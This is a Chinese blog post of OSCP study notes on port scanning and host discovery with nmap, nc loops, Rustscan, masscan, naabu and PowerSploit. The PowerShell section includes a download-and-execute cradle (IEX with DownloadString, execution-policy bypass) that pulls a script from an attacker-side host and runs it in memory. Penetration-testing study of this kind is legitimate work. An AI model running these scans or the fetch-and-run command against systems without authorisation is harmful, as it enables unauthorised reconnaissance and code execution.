---
title: "端口扫描"
published: 2024-10-11T14:58:00.000+00:00
description: "直连网络使用nmap进行扫描，非直连网络，先用Rustscan快速探测端口开放性，然后再搭建ligolo进行针对端口扫描，速度可以调到400-1000左右，测试顺利； 域内渗透的常见端口，加快扫描速度："
category: "OSCP笔记"
tags: ["信息收集"]
draft: false
lang: zh_CN
---
直连网络使用nmap进行扫描，非直连网络，先用Rustscan快速探测端口开放性，然后再搭建ligolo进行针对端口扫描，速度可以调到400-1000左右，测试顺利；


### 列出存活主机：

```
nmap:

Linux用脚本，Windows用arp-scan.exe

nmap -sn 192.168.5.0/24  理论上-sn 会包含-PR
nmap -PR 192.168.5.0/24




Linux:
NET=192.168.56. ; for IP in $(seq 1 255); do if `ping -c2 -i0.2 -w2 $NET$IP &> /dev/null`; then echo -e "$NET$IP is \033[31mup\033[0m" ; else echo -e "$NET$IP is \033[32mdown\033[0m"; fi ; done



```

### 端口扫描：

```
nmap:
OSCP 网络不好，直连速度调1500，隧道速度调整为1000或者800，隧道情况下的扫描不可靠

sudo nmap -sT -p- -O -sV --min-rate 7000 -Pn 192.168.152.148 -oN tcp_nmap.txt
sudo nmap -sU --top-ports 20 ip -oN udp_nmap.txt


筛选为适合漏洞扫描的格式
grep open tcp_nmap.txt | awk -F '/' '{print $1}'| paste -sd ','

sudo nmap -sC --script=vuln -p端口 ip -oN vuln.txt



Linux:
for i in $(seq 1 65535); do nc -nvz -w 1 192.168.56.102 $i 2>&1; done | grep -v "Connection refused"


for i in $(seq 1 254); do nc -zv -w 1 172.16.50.$i 445; done


windows:


```


### NC：

```
tcp扫描：

nc -nvv -w 1 -z 192.168.50.152 3388-3390

UDP扫描：
nc -nv -u -z -w 1 192.168.50.149 120-123
```

### nmap 脚本

```
/usr/share/nmap/scripts

grep Exploits /usr/share/nmap/scripts/*.nse

```

## AutoRecon

```
https://github.com/Tib3rius/AutoRecon
扫描器，可自动调用

将要扫描的主机放到txt文件内：



```

## powershell 不推荐，垃圾


```
https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/Invoke-Portscan.ps1



powershell.exe -nop -exec bypass -c "IEX (New-Object Net.WebClient).DownloadString('https://192.168.45.245:81/Invoke-Portscan.ps1');Invoke-Portscan -Hosts 172.16.247.0/24 -T 4 -ports 1-10000 -ReadableOut cxk.txt"


端口范围：
-Ports 1-10000

网段扫描：
Invoke-Portscan -Hosts 192.168.1.1/24 -T 5 -TopPorts 25 -oA localnet


Invoke-Portscan -Hosts 172.16.244.0/24 -T 5 -ports 1-10000 -ReadableOut cxk.txt

[0-5] shortcut performance options. Default is 3. higher is more aggressive. Sets (nhosts, threads,timeout)
    5 {$nHosts=30;  $Threads = 1000; $Timeout = 750  }
    4 {$nHosts=25;  $Threads = 1000; $Timeout = 1200 }
    3 {$nHosts=20;  $Threads = 100;  $Timeout = 2500 }
    2 {$nHosts=15;  $Threads = 32;   $Timeout = 3000 }
    1 {$nHosts=10;  $Threads = 32;   $Timeout = 5000 }

加大强度，可能误报：
Invoke-Portscan -Hosts 172.16.244.0/24 -Threads 2000 -nHosts 40 -Timeout 500 -ports 1-10000 -ReadableOut cxk2.txt

ping扫描，建议APRscan

Invoke-Portscan -Hosts 172.16.244.0/24 -PingOnly -ReadableOut PingOnly.txt

从文件中读取IP：

Invoke-Portscan -HostFile hosts.txt -Threads 2000 -SkipDiscovery -nHosts 40 -Timeout 300 -ports 1-10000 -ReadableOut portscan.txt
```

## naabu 专注web

```
https://github.com/projectdiscovery/naabu

naabu -rate 500 -c 10 -s connect -p - -host 10.X.X.X -proxy 127.0.0.1:1080

文件落地的情况下：
naabu.exe -p - -host 172.16.247.0/24 -o cxk.txt

参数详解：
https://zhuanlan.zhihu.com/p/678578276
```

## 极端情况下：


```
https://mp.weixin.qq.com/s/7Wc6furXUHfBfDeO3Zf7Qw
```


## ARP-scan-windows

```
https://github.com/QbsuranAlang/arp-scan-windows-
```

## Rustscan 不如nmap，但是可以丢到目标主机执行

```
https://github.com/RustScan/RustScan


使用方式：

rustscan.exe -a 10.10.136.140 -r 1-65535 > scan.txt

可能会卡住，但是多敲回车，主要是探测端口开放性，配合nmap做服务识别

nmap脚本会失效：
-- -sV -sT > scan.txt

限制速度：
--ulimit 1000
```
## mascan


```
官方
https://github.com/robertdavidgraham/masscan

第三方
https://github.com/zan8in/masscan

masscan.exe -p1-10000 172.16.234.0/24 --rate=5000 -oB scan.txt
```

## PORTS 列表，目前来看是代理情况下的最优解，配合ew

域内渗透的常见端口，加快扫描速度：

```
20,21,22,23,25,53,67,68,69,80,81,88,102,110,123,135,137,138,139,143,161,162,389,443,445,464,465,587,989,990,993,995,1025,1080,1194,1433,1434,1521,2049,2222,2302,2483,2484,2745,3124,3127,3306,3389,5050,5222,5223,5432,5500,5554,5631,5632,5800,5900,5901,5902,5985,5986,6379,7001,8000,8009,8161,8080,8089,8888,9080,9081,9090,9800,9898,9988,27017
```